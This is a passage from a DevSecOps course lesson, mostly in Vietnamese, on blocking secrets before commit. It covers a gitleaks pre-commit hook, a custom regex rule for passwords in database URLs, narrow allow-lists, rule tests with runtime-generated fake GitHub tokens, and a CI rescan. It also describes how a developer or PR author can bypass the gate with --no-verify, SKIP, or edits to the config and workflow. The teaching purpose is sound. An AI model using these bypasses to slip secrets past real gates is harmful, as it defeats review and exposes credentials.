<div class="note-ct">cuongthai.com keeps its secrets in an env file on the VPS, GitHub Actions runs only lint and typecheck, and deployment is done by <code>deploy-nha.sh</code>. For one person pushing straight to the main branch, CI turns red only <em>after</em> the commit is on GitHub. So for a one-person project, the local hook is the only one of this lesson’s two layers that prevents the exposure.</div>
<p>For one VPS and one person, enough means: a plain Git hook (a few lines, no Python) plus one scanning job on GitHub Actions. The pre-commit framework pays off when a repo has several people, several languages and several hooks to pin. CODEOWNERS and required checks only mean something when a second person reviews.</p>
<h3>What the interviewer will ask</h3>
<p><strong>Intern/fresher — “You have a pre-commit hook; why still scan in CI?”</strong> Sample answer: the hook runs on a personal machine, <code>--no-verify</code> skips it, and a fresh clone may not have it; CI runs in a shared place and can be a merge condition. <em>Follow-up:</em> “CI is red because of a secret, so you just fix the commit?” No: the value is on the server and must be revoked. <em>Common mistake:</em> “CI replaces the hook.” CI cannot stop a secret leaving the machine.</p>
<p><strong>Intern/fresher — “The scanner flags some test data by mistake. What do you do?”</strong> Sample answer: confirm it really is fake, add the narrowest exception (rule + path + value), record why, get it reviewed. <em>Follow-up:</em> “Why not ignore the whole test folder?” Because real keys end up there too. <em>Common mistake:</em> “Use <code>--no-verify</code> to move on.”</p>
<p><strong>1–2 years — “How could a PR author disable your secret gate?”</strong> Sample answer: edit the config, add an ignore comment, add an ignore file, or edit the workflow. Defence: take config from base, ignore the comments, CODEOWNERS on those files. <em>Follow-up:</em> “Is taking config from base enough?” No, the script and workflow still belong to the PR. <em>Common mistake:</em> treating “job is green” as proof.</p>
<p><strong>3+ years — “Roll out secret scanning to many repos without teams switching it off.”</strong> Sample answer: one shared workflow with pinned versions; block new findings, give old debt an owner; run rule test cases on every tool upgrade; a quick exception channel; measure false alarms. <em>Follow-up:</em> “How do you know the gate still works?” Plant a fake secret (canary) regularly and check it turns red. <em>Common mistake:</em> blocking on everything from day one.</p>
<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>gitleaks.toml</code>, change <code>{6,})@</code> to <code>{5,})@</code> and run <code>02-quy-tac.mjs</code>. Say what you gained and what it may cost. Then change it back.</li>
<li>Delete the line <code>condition = "AND"</code>, run <code>03-ngoai-le.mjs</code>, compare row C with row B. Put the line back.</li>
<li>Create a test repo and enable the gate:
<pre><code class="language-bash">git init -b main tmp/thu &amp;&amp; cd tmp/thu
mkdir -p .githooks scripts
cp ../../chay/dso-2-2-pre-commit/pre-commit .githooks/
cp ../../chay/dso-2-2-pre-commit/gitleaks.toml .gitleaks.toml
cp ../../chay/dso-2-2-pre-commit/ci-scan.sh scripts/
chmod +x .githooks/pre-commit scripts/ci-scan.sh
git config core.hooksPath .githooks
git add -A &amp;&amp; git commit -m "chore: secret gate"
base=$(git rev-parse HEAD)</code></pre></li>
<li>Generate a fake token, try to commit it, get around with <code>--no-verify</code>, delete the file and let the CI gate grade it:
<pre><code class="language-bash">node -e 'console.log(&#96;const t = "&#36;{"gh" + "p_" + require("crypto").randomBytes(18).toString("hex")}";&#96;)' &gt; leak.js
git add leak.js
git commit -m "feat: leak"; echo $?
git commit -m "feat: leak" --no-verify; echo $?
git rm -q leak.js &amp;&amp; git commit -m "fix: remove"
./scripts/ci-scan.sh "$base" "$(git rev-parse HEAD)"; echo $?</code></pre></li></ol>
<p><strong>Done when:</strong> step 1 prints <code>9/9 ca đúng kỳ vọng</code> (9/9 cases as expected); in step 2 row C becomes “lọt lọt lọt CHẶN”; step 4 prints codes 1, then 0, then 7 from <code>ci-scan.sh</code> even though the file was deleted. Never push this test repo anywhere.</p></div>
<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">pre-commit hook</span><span class="v">Script Git runs before creating a commit; a non-zero exit cancels it.</span></div>
<div class="kv"><span class="k">pre-commit framework</span><span class="v">Tool that installs and runs hooks listed in <code>.pre-commit-config.yaml</code>.</span></div>
<div class="kv"><span class="k">Staging area / index</span><span class="v">The content that will go into the next commit.</span></div>
<div class="kv"><span class="k">Allow-list</span><span class="v">Conditions under which the scanner ignores a finding.</span></div>
<div class="kv"><span class="k">Entropy</span><span class="v">A score of how random a string looks.</span></div>
<div class="kv"><span class="k">False positive</span><span class="v">An alert where there is no real problem.</span></div>
<div class="kv"><span class="k">Fail closed</span><span class="v">A gate that cannot run lets nothing through.</span></div>
<div class="kv"><span class="k">Required check</span><span class="v">A job that must pass before a PR can be merged.</span></div></div>
<h3>📌 Summary</h3>
<ul>
<li>The pre-commit hook is the layer that stops a secret leaving your machine; it scans the staging area and must block even when the tool is broken.</li>
<li>The pre-commit framework declares hooks in YAML, so pin <code>rev</code> by SHA; its gitleaks hook reads only the staging area, even with <code>--all-files</code>.</li>
<li>A custom rule needs test cases, and remember that <code>useDefault</code> brings skipped paths too: green does not mean every file was inspected.</li>
<li>Allow-list criteria combine with OR by default; a narrow exception needs <code>AND</code> and <code>targetRules</code>.</li>
<li><code>--no-verify</code>, fresh clones, merges and web edits all get past the hook, so CI scans again with the target branch’s config.</li>
<li>The hook is fast because it reads only what is being committed; the next lesson (<a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3</a>) scans all of history.</li></ul>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks — README</span><span class="lc-sub">Configuration, allow-lists, exit codes, the pre-commit hook and the project status notice.</span></span>
</a>
<a class="link-card" href="https://pre-commit.com/" target="_blank" rel="noopener">
  <span class="lc-ico">🪝</span>
  <span class="lc-body"><span class="lc-title">pre-commit framework</span><span class="lc-sub">The .pre-commit-config.yaml syntax, install, autoupdate --freeze, SKIP.</span></span>
</a>
<a class="link-card" href="https://git-scm.com/docs/githooks" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Git — githooks</span><span class="lc-sub">Which hook runs when, and which ones --no-verify can bypass.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks/blob/v8.30.1/config/gitleaks.toml" target="_blank" rel="noopener">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">gitleaks 8.30.1 — config/gitleaks.toml</span><span class="lc-sub">The default rules and the paths skipped when you set useDefault.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Codecov — Bash Uploader security update</span><span class="lc-sub">The official notice on the script altered in 2021: what happened and what customers had to do.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Least privilege, pinning actions by SHA, CODEOWNERS for workflows.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.2 · Chặn bí mật trước khi commit</span>
<h2>Hook làm bạn đỡ lỡ tay; chỉ cổng chạy ngoài máy bạn mới bắt được người đã bỏ qua nó</h2>
<p class="lead">Bài này dựng cổng chặn bí mật thật cho LabFlow: hook <strong>pre-commit</strong> (đoạn script Git tự chạy ngay trước khi tạo commit) dùng gitleaks, quy tắc riêng và allow-list (danh sách ngoại lệ) trong <code>.gitleaks.toml</code>, rồi một cổng CI quét lại. Học xong bạn dựng được cả hai, viết được ca thử cho quy tắc, và chỉ ra được những đường lách.</p>
<h3>Phần đã học, và phần bài này đi tiếp</h3>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/git/learn?lessonSlug=git-12-1-hooks">Git 12.1 — Hook</a>: hook là tệp chạy được mà Git gọi ở một thời điểm cố định, thoát khác 0 thì thao tác bị huỷ; thư mục <code>.git/hooks</code> không đi theo bản clone nên đội thường commit <code>.githooks</code> rồi đặt <code>core.hooksPath</code>, hoặc dùng husky.</p></div>
<p>Trong khoá này bạn cũng đã chạm gitleaks vài lần: <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">bài 0.1</a> (tệp cấu hình thiếu <code>useDefault</code> làm tắt sạch quy tắc có sẵn), <a href="/courses/devsecops/learn?lessonSlug=dso-1-2-ban-do">bài 1.2</a> (<code>gitleaks dir</code> khác quét commit), <a href="/courses/devsecops/learn?lessonSlug=dso-1-3-canh-bao">bài 1.3</a> (baseline, <code>gitleaks:allow</code>). Bài này ráp chúng thành một cổng chịu được người dùng thật.</p>
<p>Hai từ cần nhớ. <strong>Staging area</strong> hay <strong>index</strong> (khu chờ) là nơi <code>git add</code> đặt nội dung sẽ vào commit kế tiếp. <strong>gitleaks</strong> là chương trình tìm bí mật bằng cách so chữ với một bộ <strong>quy tắc</strong> (mẫu nhận dạng từng loại khoá).</p>
<h3>Ba lớp, ba việc khác nhau</h3>
<p>Hook giống việc tự sờ túi trước khi ra khỏi nhà: rẻ, nhanh, nhưng quên thì không ai nhắc. CI (<em>Continuous Integration</em>, máy chủ tự chạy kiểm tra khi bạn đẩy mã) giống cổng soát ở sân bay: không tự bỏ qua được, nhưng lúc tới đó thì hành lý đã rời nhà.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Lớp 1 · máy bạn</span><span class="lz-t">Hook pre-commit</span><span class="lz-d">Chặn trước khi commit tồn tại. Bí mật chưa đi đâu. Bỏ qua được.</span></div>
<div class="lz-step"><span class="lz-k">Lớp 2 · lúc push</span><span class="lz-t">Push protection</span><span class="lz-d">Nền tảng Git từ chối lần đẩy. Học ở bài 2.4.</span></div>
<div class="lz-step"><span class="lz-k">Lớp 3 · CI trên PR</span><span class="lz-t">Quét lại commit</span><span class="lz-d">Chặn gộp vào nhánh chính. Bí mật đã lên máy chủ, nên đỏ nghĩa là phải thu hồi.</span></div></div>
<p>Điểm hay bị hiểu sai nằm ở ô cuối. Với lỗi lint, CI đỏ thì sửa rồi đẩy lại là xong. Với bí mật, CI đỏ nghĩa là giá trị đã rời máy bạn: thu hồi trước, dọn sau (<a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>). Chỉ lớp 1 ngăn được từ gốc.</p>
<h3>Hook thuần Git: ngắn, và hỏng thì cũng chặn</h3>
<p>Cần Node 22.18 trở lên, Git, gitleaks, shellcheck, actionlint (cài theo <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">bài dựng lab</a>; Windows dùng WSL, tức Linux chạy trong Windows). Dựng thư mục làm việc:</p>
<pre><code class="language-bash">mkdir -p dso22/chay/dso-2-2-pre-commit dso22/tmp
cd dso22
npm init -y
npm i js-yaml@4
gitleaks version</code></pre>
<p>Lưu mọi tệp của bài vào <code>chay/dso-2-2-pre-commit/</code> đúng tên, và luôn chạy lệnh khi đứng ở <code>dso22</code>. Output trong bài lấy từ máy soạn (macOS arm64, Node 26.8.1, gitleaks 8.30.1, git 2.51.1). Mọi token và mật khẩu đều <strong>giả</strong>, sinh lúc chạy.</p>
<p>Tệp đầu tiên tên <code>pre-commit</code> (không đuôi). Đây là hook:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# .githooks/pre-commit — chỉ soi phần ĐÃ git add; gitleaks hỏng cũng chặn.
set -u
if ! command -v gitleaks &gt;/dev/null 2&gt;&amp;1; then
  echo "pre-commit: gitleaks is not installed, commit blocked" &gt;&amp;2
  exit 1
fi
gitleaks git --pre-commit --staged --redact --verbose --no-banner --no-color --log-level warn --exit-code 7
code=$?
case "$code" in
  0) exit 0 ;;
  7) echo "pre-commit: secret found in staged changes, commit blocked" &gt;&amp;2 ;;
  *) echo "pre-commit: gitleaks failed (exit $code), commit blocked" &gt;&amp;2 ;;
esac
exit 1</code></pre>
<p>Đọc từng cờ. <code>git --pre-commit --staged</code>: chỉ soi phần đã <code>git add</code>. <code>--redact</code>: che giá trị bí mật khi in, để terminal và log không thành bản sao mới. <code>--exit-code 7</code>: đổi mã thoát khi tìm thấy. Theo README, mặc định mã 1 dùng chung cho “có rò rỉ” và “có lỗi”; tách ra thì thông báo mới nói đúng chuyện gì xảy ra. Mọi mã khác 0 đều chặn: đó là <strong>fail closed</strong> (hỏng thì đóng cửa).</p>
<p>Tiếp theo là <code>lib.mjs</code>, đồ dùng chung cho các demo: tạo kho Git tạm, sinh bí mật giả, gọi <code>git</code> và <code>gitleaks</code> thật.</p>
<pre><code class="language-javascript">// Đồ dùng chung: kho git tạm trong tmp/, bí mật GIẢ sinh lúc chạy, gọi git và gitleaks thật.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

export const here = path.dirname(fileURLToPath(import.meta.url));
const ABC = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
export const rand = (n) =&gt; Array.from({ length: n }, () =&gt; ABC[crypto.randomInt(ABC.length)]).join('');
export const fakeToken = () =&gt; 'gh' + 'p_' + rand(36);
export const dbUrl = (password) =&gt; &#96;DATABASE_URL=postgresql://labflow:&#36;{password}@db:5432/labflow&#92;n&#96;;

// Không đọc cấu hình git của máy bạn, để kết quả giống nhau trên mọi máy
const env = {
  ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid',
};
export const run = (cwd, cmd, ...args) =&gt; spawnSync(cmd, args, { cwd, env, encoding: 'utf8' });

export function repo(name) {
  const dir = path.resolve('tmp', name);
  fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  const git = (...a) =&gt; run(dir, 'git', ...a);
  const write = (file, text) =&gt; {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), text);
  };
  const commit = (message, ...flags) =&gt; { git('add', '-A'); return git('commit', '-qm', message, ...flags); };
  const head = () =&gt; git('rev-parse', 'HEAD').stdout.trim();
  git('init', '-q', '-b', 'main');
  return { dir, git, write, commit, head };
}

// gitleaks THẬT. Mã thoát: 0 = không thấy, 7 = thấy (nhờ --exit-code 7), mã khác = hỏng
export function leaks(dir, args) {
  const r = run(dir, 'gitleaks', ...args, '--redact', '--no-banner', '--exit-code', '7',
    '--log-level', 'error', '--report-format', 'json', '--report-path', '-');
  if (![0, 7].includes(r.status)) throw new Error(&#96;gitleaks exit &#36;{r.status}: &#36;{r.stderr}&#96;);
  return JSON.parse(r.stdout || '[]');
}</code></pre>
<p>Lưu thêm tệp <code>gitleaks.toml</code> ở mục “Quy tắc riêng” bên dưới, vì demo đầu đọc nó. Rồi tới <code>01-hook.mjs</code>:</p>
<pre><code class="language-javascript">// Hook thật, git thật, gitleaks thật. Chạy: node chay/dso-2-2-pre-commit/01-hook.mjs
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken } from './lib.mjs';

const r = repo('dso22-hook');
r.write('.githooks/pre-commit', fs.readFileSync(path.join(here, 'pre-commit'), 'utf8'));
fs.chmodSync(path.join(r.dir, '.githooks/pre-commit'), 0o755);
r.write('.gitleaks.toml', fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8'));
r.write('src/config.js', 'export const token = process.env.GITHUB_TOKEN;&#92;n');
r.commit('chore: init');
r.git('config', 'core.hooksPath', '.githooks'); // mỗi bản clone phải chạy dòng này một lần

const attempt = (label, ...args) =&gt; {
  const c = r.git('commit', ...args);
  console.log(&#96;== &#36;{label}&#96;);
  const text = (c.stdout + c.stderr).split('&#92;n').filter((l) =&gt; /^(RuleID|File|Line|Secret|pre-commit)/.test(l));
  for (const l of text) console.log('   ' + l.replace(/&#92;x1b&#92;[[0-9;]*m/g, ''));
  console.log(&#96;   git commit exit &#36;{c.status}&#96;);
};

r.write('src/config.js', &#96;export const token = '&#36;{fakeToken()}';&#92;n&#96;);
r.git('add', 'src/config.js');
attempt('1. token đã git add', '-qm', 'feat: call api');

// Sửa tệp trên đĩa nhưng QUÊN git add: index vẫn còn token
r.write('src/config.js', 'export const token = process.env.GITHUB_TOKEN;&#92;n');
attempt('2. đã sửa tệp, chưa git add lại', '-qm', 'feat: call api');

r.git('add', 'src/config.js');
r.write('src/note.js', 'export const room = "LAB-201";&#92;n');
r.git('add', 'src/note.js');
r.write('scratch.env', &#96;TOKEN=&#36;{fakeToken()}&#92;n&#96;); // có token nhưng KHÔNG add
attempt('3. đã add bản sạch; còn một tệp chứa token chưa add', '-qm', 'feat: note');

r.write('src/config.js', &#96;export const token = '&#36;{fakeToken()}';&#92;n&#96;);
attempt('4. git commit -am (tự add tệp đã theo dõi)', '-am', 'wip');

const gone = run(r.dir, '/usr/bin/env', 'PATH=/usr/bin:/bin', 'git', 'commit', '-qam', 'wip');
console.log('== 5. máy không có gitleaks trong PATH');
console.log('   ' + gone.stderr.trim());
console.log(&#96;   git commit exit &#36;{gone.status}&#96;);</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/01-hook.mjs</code></pre>
<div class="out">== 1. token đã git add
   Secret:      REDACTED
   RuleID:      github-pat
   File:        src/config.js
   Line:        1
   pre-commit: secret found in staged changes, commit blocked
   git commit exit 1
== 2. đã sửa tệp, chưa git add lại
   Secret:      REDACTED
   RuleID:      github-pat
   File:        src/config.js
   Line:        1
   pre-commit: secret found in staged changes, commit blocked
   git commit exit 1
== 3. đã add bản sạch; còn một tệp chứa token chưa add
   git commit exit 0
== 4. git commit -am (tự add tệp đã theo dõi)
   Secret:      REDACTED
   RuleID:      github-pat
   File:        src/config.js
   Line:        1
   pre-commit: secret found in staged changes, commit blocked
   git commit exit 1
== 5. máy không có gitleaks trong PATH
   pre-commit: gitleaks is not installed, commit blocked
   git commit exit 1</div>
<p>Ca 2 đáng dừng lại. Bạn đã sửa tệp trên đĩa nhưng quên <code>git add</code>: index vẫn giữ bản có token, và commit sẽ lấy từ index. Hook đúng khi tiếp tục chặn. Ca 3 là mặt còn lại: tệp chứa token mà chưa add thì hook không nói gì, vì nó không vào commit. Hook gác <em>commit</em>, không gác ổ đĩa của bạn. Ca 5 giấu gitleaks bằng cách thu hẹp <code>PATH</code> (danh sách thư mục tìm lệnh) còn <code>/usr/bin:/bin</code>; nếu máy bạn cài gitleaks đúng vào đó thì ca này ra khác.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “quên cài gitleaks thì hook tự bỏ qua cho đỡ phiền”.</strong> Viết <code>command -v gitleaks || exit 0</code> nghĩa là máy mới nào cũng xanh. Người mới tưởng mình được bảo vệ. Cách tránh: thiếu công cụ thì chặn và in một câu nói rõ phải cài gì (ca 5).</p></div>
<h3>Khung pre-commit: khai bằng một tệp YAML, ghim phiên bản</h3>
<p><strong>pre-commit framework</strong> (khung pre-commit) là một công cụ viết bằng Python, trùng tên với hook. Thay vì tự viết script, bạn liệt kê hook trong <code>.pre-commit-config.yaml</code>; khung tự tải đúng phiên bản của từng hook và chạy chúng. Hình dung nó như <code>package.json</code> dành cho hook. <strong>YAML</strong> là định dạng cấu hình viết bằng thụt lề.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">.pre-commit-config.yaml</span><span class="lz-v">Được commit vào repo: dùng hook nào, từ kho nào, ở <code>rev</code> (phiên bản) nào.</span></div>
<div class="lz-layer"><span class="lz-k">pre-commit install</span><span class="lz-v">Mỗi người chạy một lần cho mỗi bản clone: ghi tệp <code>.git/hooks/pre-commit</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Bộ đệm</span><span class="lz-v">Môi trường của từng hook được dựng ở <code>~/.cache/pre-commit</code> (mặc định), lần sau dùng lại.</span></div>
<div class="lz-layer"><span class="lz-k">Lúc git commit</span><span class="lz-v">Khung cất tạm phần chưa add, chạy hook trên phần đã add, rồi trả lại.</span></div></div>
<p>Tệp cho LabFlow (trong thư mục bài lưu tên <code>pre-commit-config.yaml</code>; trong repo thật đặt tên <code>.pre-commit-config.yaml</code> ở gốc):</p>
<pre><code class="language-yaml"># Đặt tên .pre-commit-config.yaml ở gốc repo
minimum_pre_commit_version: '4.4.0'
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: 83d9cd684c87d95d656c1458ef04895a7f1cbd8e # frozen: v8.30.1
    hooks:
      - id: gitleaks
  - repo: local
    hooks:
      - id: shellcheck
        name: shellcheck
        entry: shellcheck
        language: unsupported
        types: [shell]</code></pre>
<p>Ba điều cần hiểu:</p>
<ul>
<li><code>rev</code> là mã <strong>SHA</strong> (mã băm 40 ký tự của đúng một commit) của thẻ <code>v8.30.1</code>, kèm chú thích phiên bản. Tag (nhãn phiên bản) có thể bị dời, SHA thì không. Lệnh <code>pre-commit autoupdate --freeze</code> ghi đúng dạng này khi nâng bản. Tài liệu của khung nói không hỗ trợ đặt <code>rev</code> là tên nhánh.</li>
<li><code>id: gitleaks</code> là hook do chính repo gitleaks khai. Ở bản v8.30.1, lệnh của nó là <code>gitleaks git --pre-commit --redact --staged --verbose</code>, kèm <code>pass_filenames: false</code>: khung <em>không</em> đưa danh sách tệp cho nó. Nó tự đọc <code>.gitleaks.toml</code> ở gốc repo.</li>
<li><code>repo: local</code> là hook dùng công cụ đã cài sẵn trên máy. <code>language: unsupported</code> nghĩa là khung không dựng môi trường cho nó; trước bản 4.4.0 giá trị này tên là <code>system</code>, vì vậy tệp đòi <code>minimum_pre_commit_version</code>.</li></ul>
<pre><code class="language-bash">pipx install pre-commit              # trang chính thức ghi: pip install pre-commit
pre-commit install                   # một lần cho mỗi bản clone
pre-commit run --all-files           # đưa mọi tệp cho các hook CÓ nhận danh sách tệp
#  CHÚ Ý: --all-files KHÔNG làm hook gitleaks quét cả repo, nó vẫn chỉ soi phần đã add
#  muốn quét tệp hiện có:  gitleaks dir .
#  muốn quét lịch sử:      gitleaks git .   (commit merge: xem mục "Cổng CI")
pre-commit autoupdate --freeze       # nâng rev, giữ dạng SHA
SKIP=gitleaks git commit -m "wip"    # bỏ qua ĐÚNG một hook</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có pre-commit) — trên máy bạn, cần thấy:</strong> sau <code>install</code>, có tệp <code>.git/hooks/pre-commit</code>; lần chạy đầu lâu hơn hẳn vì phải tải và dựng môi trường hook; commit một token giả thì hook <code>gitleaks</code> báo hỏng và commit không được tạo. <strong>Đạt khi</strong> thấy đủ ba điều. Lệnh gitleaks mà hook này gọi đã chạy thật ở các demo của bài. Điều nói về <code>--all-files</code> suy ra từ khai báo hook và từ việc chạy đúng lệnh đó khi khu chờ rỗng (mục “Cổng CI”, demo <code>09-pham-vi.mjs</code>), chưa chạy qua khung.</p></div>
<p>Hai chỗ người mới hay vấp:</p>
<ul>
<li><strong>Repo đang dùng husky.</strong> husky đặt <code>core.hooksPath</code>. Theo mã nguồn của khung (đọc ngày 08/12/2026), <code>pre-commit install</code> khi đó từ chối với dòng <code>Cowardly refusing to install hooks with &#96;core.hooksPath&#96; set.</code> Chọn một trong hai: giữ husky và gọi gitleaks trong <code>.husky/pre-commit</code> (hợp dự án Node), hoặc bỏ husky và dùng khung (hợp repo nhiều ngôn ngữ như LabFlow có cả Java và JavaScript).</li>
<li><strong>Chạy lại hook gitleaks trong CI.</strong> Lệnh của hook có <code>--staged</code>. Trên CI, mã đã được commit hết, khu chờ rỗng, nên nó quét 0 byte rồi báo xanh. Thêm <code>pre-commit run --all-files</code> cũng <em>không</em> đổi được điều đó, vì hook này không nhận danh sách tệp. Muốn quét tệp hiện có thì gọi <code>gitleaks dir .</code>; quét lịch sử thì gọi <code>gitleaks git</code> (xem mục “Cổng CI”). Cột đầu của bảng ở mục đó cho thấy lệnh của hook xanh trên mọi PR.</li></ul>
<h3>Quy tắc riêng trong .gitleaks.toml</h3>
<p><a href="/courses/devsecops/learn?lessonSlug=dso-2-1-neu-da-hoc">Bài 2.1</a> đã thấy bộ quy tắc mặc định bỏ lọt mật khẩu nằm trong <code>DATABASE_URL</code>. Đó là chuỗi không theo mẫu của nhà cung cấp nào, nên dự án phải tự dạy máy. <strong>TOML</strong> là định dạng cấu hình dạng <code>khoá = giá trị</code> chia theo khối. Lưu thành <code>gitleaks.toml</code> trong thư mục bài; trong repo thật tên là <code>.gitleaks.toml</code>:</p>
<pre><code class="language-text">title = "LabFlow secret rules"

# Giữ toàn bộ quy tắc mặc định rồi cộng thêm quy tắc của dự án
[extend]
useDefault = true

[[rules]]
id = "labflow-db-url"
description = "Password inside a database or Redis connection URL"
regex = '''(?i)&#92;b(?:postgres(?:ql)?|mysql|mongodb(?:&#92;+srv)?|rediss?)://[^&#92;s:/@'"]*:([^&#92;s@'"]{6,})@[^&#92;s'"]+'''
secretGroup = 1
keywords = ["postgres", "mysql", "mongodb", "redis"]

  # Chỗ điền mẫu thì không phải mật khẩu
  [[rules.allowlists]]
  description = "placeholders"
  regexTarget = "secret"
  regexes = ['''^&#92;$&#92;{[A-Z_]+&#92;}$''', '''^&lt;[^&gt;]+&gt;$''', '''^CHANGE_ME$''']

# Ngoại lệ hẹp: đúng quy tắc này, đúng thư mục này VÀ đúng giá trị giả này
[[allowlists]]
description = "fake password of the throwaway test database (owner: backend, review 2027-03)"
targetRules = ["labflow-db-url"]
condition = "AND"
paths = ['''^test/fixtures/''']
regexTarget = "secret"
regexes = ['''^fixture-only-password$''']</code></pre>
<table><thead><tr><th>Dòng</th><th>Nghĩa</th></tr></thead><tbody>
<tr><td><code>[extend] useDefault = true</code></td><td>Giữ bộ quy tắc mặc định, quy tắc dưới đây là cộng thêm.</td></tr>
<tr><td><code>regex</code></td><td><strong>Regular expression</strong> (biểu thức chính quy): khuôn mô tả chuỗi cần tìm. Ở đây: <code>giao-thức://tên:MẬT_KHẨU@máy</code>.</td></tr>
<tr><td><code>secretGroup = 1</code></td><td>Phần bí mật là nhóm ngoặc thứ nhất, tức riêng mật khẩu. Nhờ vậy <code>--redact</code> che đúng nó và allow-list so đúng nó.</td></tr>
<tr><td><code>keywords</code></td><td>Từ khoá lọc nhanh: đoạn chữ không chứa từ nào thì khỏi chạy regex.</td></tr>
<tr><td><code>[[rules.allowlists]]</code></td><td>Ngoại lệ chỉ của quy tắc này: <code>&#36;{DB_PASSWORD}</code>, <code>&lt;password&gt;</code>, <code>CHANGE_ME</code> là chỗ điền, không phải mật khẩu.</td></tr></tbody></table>
<div class="callout danger"><p><strong><code>useDefault = true</code> kéo theo cả danh sách bỏ qua mặc định.</strong> Bạn được bộ quy tắc có sẵn, đồng thời được luôn allow-list đường dẫn của nó. Ở bản 8.30.1, gitleaks <em>không soi</em> các tệp khớp danh sách này, kể cả bằng quy tắc riêng của bạn. Cổng xanh vì vậy <strong>không</strong> có nghĩa là mọi tệp đã được soi. Danh sách đầy đủ: <a href="https://github.com/gitleaks/gitleaks/blob/v8.30.1/config/gitleaks.toml" target="_blank" rel="noopener">config/gitleaks.toml trong repo gitleaks</a>.</p></div>
<table><thead><tr><th>Nhóm bị bỏ qua (trích)</th><th>Ví dụ</th></tr></thead><tbody>
<tr><td>Lock file (tệp khoá phiên bản gói)</td><td><code>package-lock.json</code>, <code>yarn.lock</code>, <code>pnpm-lock.yaml</code>, <code>poetry.lock</code></td></tr>
<tr><td>Thư viện chép vào dự án</td><td><code>node_modules/</code>, <code>bower_components/</code>, một số đường dẫn trong <code>vendor/</code></td></tr>
<tr><td>Một số tệp nhị phân và tài liệu</td><td>ảnh, phông chữ, <code>.pdf</code>, <code>.docx</code>, <code>.xlsx</code>, <code>.exe</code></td></tr>
<tr><td>Chính tệp cấu hình của gitleaks</td><td>đường dẫn chứa <code>gitleaks.toml</code>, gồm cả <code>.gitleaks.toml</code></td></tr></tbody></table>
<p>Ví dụ: ai đó lỡ <code>git add -f node_modules/x/db.env</code>, hoặc token của kho gói riêng nằm trong URL ở <code>package-lock.json</code>. Cả hook lẫn <code>ci-scan.sh</code> đều im (demo <code>09-pham-vi.mjs</code> ở mục “Cổng CI” chạy thật điều này). Cách phòng: không commit <code>node_modules</code>; để người review xem kỹ thay đổi ở những đường dẫn trên; không dán bí mật làm ví dụ vào tệp cấu hình gitleaks. Nếu buộc phải soi chúng, bạn phải tự giữ một bản cấu hình đầy đủ đã bỏ các dòng đó thay cho <code>useDefault</code>, và tự cập nhật nó khi nâng bản (cách này bài chưa chạy thử).</p>
<p>Quy tắc cũng là code, nên cũng cần test. Mỗi ca ghi rõ muốn chặn hay cho qua. <code>02-quy-tac.mjs</code>:</p>
<pre><code class="language-javascript">// "Unit test" cho quy tắc: mỗi dòng là một ca, có kỳ vọng. Quét đúng kiểu hook (--staged).
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, rand, dbUrl, leaks } from './lib.mjs';

const config = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const url = (u) =&gt; &#96;URL=&#36;{u}&#92;n&#96;;
const cases = [
  ['mật khẩu Postgres ngẫu nhiên', 'src/.env.prod', dbUrl(rand(16)), true],
  ['Redis không có tên người dùng', 'src/redis.env', url(&#96;redis://:&#36;{rand(16)}@cache:6379&#96;), true],
  ['chỗ điền &#36;{DB_PASSWORD}', 'compose.yml', dbUrl('&#36;{DB_PASSWORD}'), false],
  ['chỗ điền &lt;password&gt;', 'README.md', dbUrl('&lt;password&gt;'), false],
  ['chỗ điền CHANGE_ME', '.env.example', dbUrl('CHANGE_ME'), false],
  ['mật khẩu giả, đúng trong test/fixtures/', 'test/fixtures/db.env', dbUrl('fixture-only-password'), false],
  ['mật khẩu giả đó, nhưng nằm ở src/', 'src/db.env', dbUrl('fixture-only-password'), true],
  ['mật khẩu lạ nằm trong test/fixtures/', 'test/fixtures/db.env', dbUrl(rand(16)), true],
